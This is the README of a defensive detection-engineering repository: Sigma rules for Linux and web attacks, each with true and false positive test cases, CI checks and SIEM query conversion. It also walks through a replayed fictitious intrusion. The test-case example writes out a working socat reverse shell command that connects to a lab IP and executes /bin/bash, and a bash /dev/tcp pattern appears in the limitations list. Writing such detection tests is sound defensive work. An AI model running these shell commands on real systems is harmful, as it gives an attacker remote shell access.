# detection-as-code

**English** | [Français](README.fr.md)

![CI](https://github.com/ilyes-benkhadra/detection-as-code/actions/workflows/ci.yml/badge.svg)
![Rules](https://img.shields.io/badge/Sigma%20rules-22-blue)
![ATT&CK](https://img.shields.io/badge/MITRE%20ATT%26CK-18%20techniques-red)

> Linux and web detection rules written in **Sigma** and treated like code: every rule has
> its test cases, the CI refuses an untested rule, and the **Splunk** and **Elastic**
> queries are generated automatically.

## Why this project

In a SOC, a detection rule that has never been tested is a rule nobody can trust: either
it does not trigger on the day of the attack, or it drowns the analysts in false
positives. *Detection-as-code* applies software development practices to rules:
versioning, review, automated tests and deployment through CI.

I wrote these rules from what I observed in the lab during my school SOC project (Wazuh +
Security Onion): SQLi on Juice Shop, Log4Shell on Solr, reverse shells, persistence. The
rule on *already substituted* Log4Shell traces comes from a field observation: Log4j
rewrites `${jndi:...}` in its own log, so searching for "jndi" finds nothing.

## What the repository does

```text
rules/            22 Sigma rules (Linux processes, files, SSH, web, Java applications)
tests/cases/      for each rule: events that MUST and MUST NOT trigger it
dac/engine.py     engine that runs a Sigma rule on a JSON event (through pySigma)
dac/cli.py        dac validate | test | convert | coverage | hunt
samples/          full intrusion scenario for the demonstration
docs/             ATT&CK coverage map + ATT&CK Navigator layer
```

```mermaid
flowchart LR
    A[Sigma rule<br/>+ test cases] --> B{GitHub Actions CI}
    B --> C[dac validate<br/>metadata, ATT&CK]
    B --> D[dac test<br/>TP / TN]
    B --> E[dac coverage --check]
    B --> F[dac convert]
    F --> G[Splunk SPL]
    F --> H[Elastic Lucene]
    F --> I[ES/QL]
```

## Quick start

```bash
python -m venv .venv && source .venv/bin/activate
pip install -e ".[dev]"

dac test                                   # true positive / true negative table
dac convert -o build                       # SIEM queries in build/
dac hunt samples/scenario-intrusion.jsonl  # replays a full intrusion
```

## Demonstration: a reconstructed intrusion

`samples/scenario-intrusion.jsonl` contains 20 events from a fictitious attack (plus a
little normal traffic). `dac hunt` raises 14 alerts from it, in chronological order, which
tell the story of the attack from start to finish (the tool prints the rule titles in
French):

| Time | Severity | Alert | ATT&CK |
| --- | --- | --- | --- |
| 01:58 | medium | Vulnerability scanner (Nikto) | T1595.002 |
| 02:00 | high | SSH brute force from a single address (correlation) | T1110.001 |
| 02:03 | high | SQL injection in the URL | T1190 |
| 02:05 | high | System command passed to a webshell | T1505.003 |
| 02:05 | high | Bash reverse shell via /dev/tcp | T1059.004 |
| 02:06 | high | Shell stabilization with pty.spawn | T1059.006 |
| 02:06 | medium | Search for SUID binaries | T1083 |
| 02:07 | medium | Script downloaded and executed (curl \| sh) | T1105 |
| 02:09 | high | SUID bit set on a file | T1548.001 |
| 02:10 | low | Local account creation | T1136.001 |
| 02:10 | medium | SSH key added (authorized_keys) | T1098.004 |
| 02:10 | medium | Cron persistence (process + file) | T1053.003 |
| 02:11 | high | History clearing | T1070.003 |

The two legitimate events (normal browsing, a user's `ls`) trigger nothing.

## How a rule is tested

Each rule `rules/.../X.yml` has a file `tests/cases/X.yml`:

```yaml
match:        # must trigger the rule
  - {Image: /usr/bin/socat, CommandLine: "socat TCP:192.168.22.171:4444 EXEC:/bin/bash"}
no_match:     # must NOT trigger it (similar legitimate uses)
  - {Image: /usr/bin/socat, CommandLine: "socat TCP-LISTEN:8080,fork TCP:127.0.0.1:3000"}
```

The true negatives are chosen to be **close** to the attack (a port-forwarding `socat`, a
`crontab -l`, a `chmod 755`): that is where false positives come from in production.
Correlation rules (brute force) are tested on a series of timestamped events with the
expected alerts.

The engine (`dac/engine.py`) walks the condition tree produced by pySigma and supports the
common modifiers: `contains`, `startswith`, `endswith`, `all`, `re`, `cidr`, `cased`,
`exists`, numeric comparisons, `1 of`, `all of`, `not`, full-text keywords and
`event_count` correlations with `group-by` and a sliding window.

## Coverage

See [docs/coverage.md](docs/coverage.md) (in French), generated from the rules' tags. The
file [docs/attack-navigator-layer.json](docs/attack-navigator-layer.json) opens in
[ATT&CK Navigator](https://mitre-attack.github.io/attack-navigator/) ("Open Existing
Layer" → "Upload from local").

## Known (and accepted) limitations

- **A command line can be bypassed**: `/usr/bin/s\ocat`, a renamed copy of `nc`, or an
  environment variable slip past most process rules. That is why detections are layered
  (process, file, network).
- **`bash -i >& /dev/tcp/...` typed in an already open shell** creates no process: only a
  network sensor (Suricata, Zeek) sees it.
- **Lucene does not support every regex pattern** and ES|QL does not support full-text
  keywords: `dac convert` reports it instead of producing a wrong query.
- The engine is for tests, not for production: a SIEM does the actual execution.

## Adding a rule

1. Write `rules/<category>/<name>.yml` (title, description, ATT&CK, false positives).
2. Write `tests/cases/<name>.yml` with at least one true positive and some close true
   negatives.
3. Run `dac test && dac coverage`, then open a pull request: the CI does the rest.

## Ideas

- Automatic conversion to and validation with **Wazuh** (`wazuh-logtest` in the CI).
- Windows rules (Sysmon): LSASS, RDP, encoded PowerShell.
- Replaying real logs captured in the lab (see the `purple-team-lab` project).

## License

MIT
